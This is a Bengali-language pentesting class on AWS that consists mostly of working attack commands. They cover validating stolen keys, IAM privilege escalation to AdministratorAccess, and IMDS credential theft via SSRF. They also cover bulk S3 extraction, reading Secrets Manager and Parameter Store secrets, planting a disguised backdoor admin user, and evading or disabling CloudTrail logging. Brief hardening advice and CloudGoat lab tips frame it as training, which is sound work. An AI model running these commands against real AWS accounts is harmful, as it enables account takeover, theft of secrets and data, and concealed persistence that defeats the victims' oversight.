# ক্লাস ০১: AWS Pentesting Deep Dive — IAM, S3, EC2, Lambda, IMDS, CloudTrail ☁️

> **লেভেল:** Advanced | **সময়:** ৬ ঘণ্টা | **পূর্বশর্ত:** Linux basics, Web basics

---

## 🎯 এই ক্লাসে যা শিখব

- AWS architecture ও attack surface
- IAM misconfiguration exploitation
- S3 bucket misconfiguration → data breach
- EC2 metadata service (IMDS) abuse
- Lambda function exploitation
- CloudTrail bypass ও detection evasion
- Privilege escalation in AWS
- Automated AWS recon tools
- Real attack scenarios & kill chains

---

## 🏗️ AWS Attack Surface Overview

```
AWS Pentesting Scope:
┌─────────────────────────────────────────┐
│  IAM (Identity & Access Management)     │  ← misconfigured = full takeover
│  S3 (Simple Storage Service)            │  ← public buckets = data breach
│  EC2 (Elastic Compute Cloud)            │  ← IMDS = credential theft
│  Lambda (Serverless Functions)          │  ← env vars = secrets
│  RDS (Relational Database)              │  ← exposed DB = data dump
│  Secrets Manager / Parameter Store     │  ← hardcoded keys
│  CloudTrail / CloudWatch               │  ← logging (bypass this!)
│  API Gateway                           │  ← unauthenticated endpoints
│  ECS/EKS (Container Services)          │  ← container escape
│  STS (Security Token Service)          │  ← assume role chains
└─────────────────────────────────────────┘
```

---

## 🔧 Tool Setup

```bash
# ══════════════════════════════════════
# AWS CLI SETUP
# ══════════════════════════════════════
pip3 install awscli
aws configure
# AWS Access Key ID: AKIA...
# AWS Secret Access Key: ...
# Default region: us-east-1
# Default output: json

# Or with stolen credentials:
export AWS_ACCESS_KEY_ID="AKIA..."
export AWS_SECRET_ACCESS_KEY="..."
export AWS_SESSION_TOKEN="..."  # if temporary creds

# Who am I?
aws sts get-caller-identity
# Returns: Account, UserId, Arn

# ══════════════════════════════════════
# ENUMERATION TOOLS
# ══════════════════════════════════════
# Pacu (AWS exploitation framework):
git clone https://github.com/RhinoSecurityLabs/pacu
cd pacu && pip3 install -r requirements.txt
python3 pacu.py

# CloudMapper (visualize AWS environment):
pip3 install cloudmapper
cloudmapper collect --account ACCOUNT_ID
cloudmapper visualize

# ScoutSuite (multi-cloud audit):
pip3 install scoutsuite
scout aws --access-key-id KEY --secret-access-key SECRET

# Prowler (security assessment):
pip3 install prowler
prowler aws

# WeirdAAL (AWS attack library):
git clone https://github.com/carnal0wnage/weirdAAL
pip3 install -r requirements.txt
```

---

## 🔍 Phase 1: Recon & Enumeration

```bash
# ══════════════════════════════════════
# FIND AWS KEYS (OSINT)
# ══════════════════════════════════════
# GitHub search for leaked keys:
# site:github.com "AKIA" "secret_access_key"
# site:github.com "amazonaws.com" "aws_secret"

# trufflehog (scan repos for secrets):
pip3 install trufflehog
trufflehog git https://github.com/target/repo
trufflehog github --org=targetorg

# gitleaks:
go install github.com/gitleaks/gitleaks/v8@latest
gitleaks detect --source /path/to/repo

# AWS key format:
# Access Key: AKIA... (20 chars) or ASIA... (temporary)
# Secret Key: 40 chars alphanumeric

# Validate stolen key:
aws sts get-caller-identity \
    --access-key-id AKIAIOSFODNN7EXAMPLE \
    --secret-access-key wJalrXUtnFEMI/K7MDENG/...

# ══════════════════════════════════════
# IAM ENUMERATION
# ══════════════════════════════════════
# What can I do?
aws iam get-user                          # current user
aws iam list-attached-user-policies --user-name USER
aws iam list-user-policies --user-name USER
aws iam get-user-policy --user-name USER --policy-name POLICY

# List all users (if permissions allow):
aws iam list-users
aws iam list-roles
aws iam list-groups
aws iam list-policies --scope Local        # custom policies

# Get policy details (what does it allow?):
aws iam get-policy --policy-arn arn:aws:iam::ACCOUNT:policy/POLICY
aws iam get-policy-version \
    --policy-arn arn:aws:iam::ACCOUNT:policy/POLICY \
    --version-id v1

# Enumerate without permissions (brute force):
# enumerate-iam tool:
pip3 install enumerate-iam
enumerate-iam --access-key AKIA... --secret-key SECRET...
# Tries every AWS API call to see what's allowed!

# ══════════════════════════════════════
# S3 BUCKET ENUMERATION
# ══════════════════════════════════════
# List current buckets:
aws s3 ls
aws s3 ls s3://bucket-name --recursive

# Find public buckets (no auth needed!):
# Tool: s3scanner
pip3 install s3scanner
s3scanner scan --bucket target-company

# Manual check:
curl https://bucket-name.s3.amazonaws.com/
# If returns XML with files → PUBLIC!

# Common naming patterns:
target-backups, target-logs, target-dev, target-prod,
target-assets, target-data, company-name-2024

# Gray hat S3 tools:
# AWSBucketDump: download contents
python3 AWSBucketDump.py -l bucket.txt

# ══════════════════════════════════════
# EC2 ENUMERATION
# ══════════════════════════════════════
aws ec2 describe-instances --output table
aws ec2 describe-security-groups       # firewall rules
aws ec2 describe-vpcs                  # network topology
aws ec2 describe-snapshots --owner-ids self  # disk snapshots!

# Public snapshots (data exposure!):
aws ec2 describe-snapshots --filters Name=status,Values=completed \
    Name=visibility,Values=public --owner-ids ACCOUNT_ID

# RDS databases:
aws rds describe-db-instances
aws rds describe-db-snapshots --include-public
```

---

## 💣 Phase 2: Exploitation

```bash
# ══════════════════════════════════════
# IAM PRIVILEGE ESCALATION
# ══════════════════════════════════════
# If you have: iam:AttachUserPolicy or iam:PutUserPolicy
# → Give yourself AdministratorAccess!

# Method 1: Attach existing admin policy:
aws iam attach-user-policy \
    --user-name CURRENT_USER \
    --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# Method 2: Create custom admin policy:
cat > admin_policy.json << 'JSON'
{
    "Version": "2012-10-17",
    "Statement": [{
        "Effect": "Allow",
        "Action": "*",
        "Resource": "*"
    }]
}
JSON
aws iam put-user-policy \
    --user-name CURRENT_USER \
    --policy-name pwned \
    --policy-document file://admin_policy.json

# Method 3: If you have iam:PassRole + lambda:CreateFunction
# → Create Lambda with Admin role → invoke → admin!

# Method 4: If you have iam:CreateLoginProfile
aws iam create-login-profile \
    --user-name admin \
    --password 'P@ssw0rd123!' \
    --no-password-reset-required
# → Login to AWS console as admin!

# ══════════════════════════════════════
# EC2 IMDS (INSTANCE METADATA SERVICE)
# ══════════════════════════════════════
# From inside EC2 instance (or via SSRF!):
# IMDSv1 (no token needed):
curl http://169.254.169.254/latest/meta-data/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
# Response: ec2-admin-role-name

curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ec2-admin-role-name
# Response:
# {
#   "AccessKeyId": "ASIA...",
#   "SecretAccessKey": "...",
#   "Token": "...",
#   "Expiration": "..."
# }

# Use stolen credentials:
export AWS_ACCESS_KEY_ID="ASIA..."
export AWS_SECRET_ACCESS_KEY="..."
export AWS_SESSION_TOKEN="..."
aws sts get-caller-identity

# IMDSv2 bypass (requires PUT for token first):
# Get token:
TOKEN=$(curl -s -X PUT \
    -H "X-aws-ec2-metadata-token-ttl-seconds: 21600" \
    http://169.254.169.254/latest/api/token)

# Use token:
curl -H "X-aws-ec2-metadata-token: $TOKEN" \
    http://169.254.169.254/latest/meta-data/iam/security-credentials/

# ══════════════════════════════════════
# S3 DATA EXTRACTION
# ══════════════════════════════════════
# Download bucket:
aws s3 sync s3://target-bucket . --no-sign-request  # public bucket
aws s3 sync s3://target-bucket . --region us-east-1  # with creds

# Search for sensitive files:
aws s3 ls s3://bucket --recursive | grep -i \
    "password\|secret\|key\|token\|config\|backup\|dump\|credential"

# Download everything interesting:
aws s3 cp s3://bucket/database.bak .
aws s3 cp s3://bucket/.env .
aws s3 cp s3://bucket/config.json .

# ══════════════════════════════════════
# LAMBDA EXPLOITATION
# ══════════════════════════════════════
# List Lambda functions:
aws lambda list-functions --output table

# Get function details (env variables = secrets!):
aws lambda get-function --function-name FUNCTION_NAME
# Look for: DATABASE_URL, API_KEY, SECRET_KEY in Environment

# Get function code:
aws lambda get-function --function-name FUNCTION_NAME \
    --query 'Code.Location' --output text | xargs wget -O function.zip
unzip function.zip  # source code!

# Invoke function:
aws lambda invoke --function-name FUNCTION_NAME \
    --payload '{"key":"value"}' output.json

# If execution role has too many permissions → abuse it!
# Lambda runs as IAM role → what does role allow?

# ══════════════════════════════════════
# SECRETS MANAGER
# ══════════════════════════════════════
# List secrets:
aws secretsmanager list-secrets

# Read secret value:
aws secretsmanager get-secret-value --secret-id SECRET_NAME
# → Database passwords, API keys, SSH keys!

# Parameter Store:
aws ssm get-parameters-by-path --path "/" --recursive --with-decryption
aws ssm get-parameter --name "/prod/database/password" --with-decryption
```

---

## 🕵️ Phase 3: Persistence & Evasion

```bash
# ══════════════════════════════════════
# PERSISTENCE
# ══════════════════════════════════════
# Create backdoor IAM user:
aws iam create-user --user-name backup-service
aws iam create-access-key --user-name backup-service
aws iam attach-user-policy \
    --user-name backup-service \
    --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# Create backdoor in Lambda:
# Add admin role to existing Lambda → lambda runs your code anytime

# ══════════════════════════════════════
# CLOUDTRAIL EVASION
# ══════════════════════════════════════
# CloudTrail logs all API calls → find evasion techniques

# Slow down (rate limiting):
# Many API calls fast → alerts!
# Sleep between calls:
for service in $(cat services.txt); do
    aws $service list-... 2>/dev/null
    sleep 2  # avoid rate limit alerts
done

# Use Pacu's evasion modules:
# In Pacu:
run cloudtrail__download_event_history
run cloudtrail__disable  # if you have cloudtrail:StopLogging!

# Low-noise approach:
# Use Enumerate-IAM with delay
# Use ScoutSuite in "stealth" mode

# ══════════════════════════════════════
# ASSUME ROLE CHAINS
# ══════════════════════════════════════
# Find assumable roles:
aws iam list-roles | grep AssumeRolePolicyDocument

# Assume a more privileged role:
aws sts assume-role \
    --role-arn arn:aws:iam::ACCOUNT:role/PrivilegedRole \
    --role-session-name attack

# Use assumed role credentials:
export AWS_ACCESS_KEY_ID="ASIA..."
export AWS_SECRET_ACCESS_KEY="..."
export AWS_SESSION_TOKEN="..."
```

---

## 🎯 Real Attack Scenario: SSRF → IMDS → Full Account Takeover

```bash
# Step 1: Find SSRF in web app (see class-11 for SSRF)
# Vulnerable endpoint: https://webapp.aws.com/fetch?url=

# Step 2: Hit IMDS via SSRF:
curl "https://webapp.aws.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
# Response: webapp-ec2-role

curl "https://webapp.aws.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/webapp-ec2-role"
# Response: AccessKeyId, SecretAccessKey, Token

# Step 3: Use credentials locally:
export AWS_ACCESS_KEY_ID="ASIA..."
export AWS_SECRET_ACCESS_KEY="..."
export AWS_SESSION_TOKEN="..."

# Step 4: Enumerate what role allows:
enumerate-iam --access-key $AWS_ACCESS_KEY_ID \
              --secret-key $AWS_SECRET_ACCESS_KEY \
              --session-token $AWS_SESSION_TOKEN

# Step 5: Escalate privileges
# (depends on what the role can do)

# Step 6: Profit
aws s3 ls  # all buckets
aws ec2 describe-instances  # all EC2
aws secretsmanager list-secrets  # all secrets
```

---

## 🛡️ AWS Security Hardening (Defense)

```bash
# 1. Enable MFA for root and all IAM users
# 2. Use IAM roles (not access keys) for EC2/Lambda
# 3. Enable CloudTrail in ALL regions
# 4. Enable GuardDuty (threat detection)
# 5. Enable Security Hub
# 6. S3 Block Public Access at organization level
# 7. Enable IMDSv2 only (block IMDSv1)
aws ec2 modify-instance-metadata-options \
    --instance-id i-xxx \
    --http-tokens required \
    --http-endpoint enabled

# 8. Use AWS Config for compliance checking
# 9. Least privilege IAM policies (use Access Analyzer)
# 10. Enable AWS Organizations SCPs (guardrails)
```

---

## 🎩 Pro Tips

```bash
# Tip 1: AKIA vs ASIA
# AKIA = long-term access key (IAM user)
# ASIA = temporary key (assumed role / instance profile)
# ASIA expires in 1-12 hours → work fast!

# Tip 2: Check key validity without triggering alerts
# sts:GetCallerIdentity is NOT logged by default in some configs
aws sts get-caller-identity  # usually safe first call

# Tip 3: Cross-account assume role
# Sometimes you can assume a role in a DIFFERENT AWS account!
# Look for trust policies that allow external accounts

# Tip 4: S3 presigned URLs
# Even "private" objects can be accessed if you have a valid presigned URL
# Look for presigned URLs in JS code, emails, etc.

# Tip 5: AWS marketplace AMIs with backdoors
# Some AMIs have backdoor users — always verify before using!

# Tip 6: CloudGoat for practice
# Vulnerable-by-design AWS environment:
pip3 install cloudgoat
cloudgoat config profile default
cloudgoat create iam_privesc_by_rollback
# → Realistic AWS attack scenarios!
```

---

## ✅ চেকলিস্ট

- [ ] AWS CLI সেটআপ করেছি ও `sts get-caller-identity` চালিয়েছি
- [ ] enumerate-iam দিয়ে IAM permissions enumerate করেছি
- [ ] Public S3 bucket খুঁজে পেয়েছি ও contents download করেছি
- [ ] IMDS থেকে IAM credentials extract করেছি (lab-এ)
- [ ] Lambda function-এর environment variables থেকে secrets পেয়েছি
- [ ] Secrets Manager থেকে secret values read করেছি
- [ ] CloudGoat `iam_privesc_by_rollback` scenario complete করেছি
- [ ] Pacu framework দিয়ে AWS environment exploit করেছি
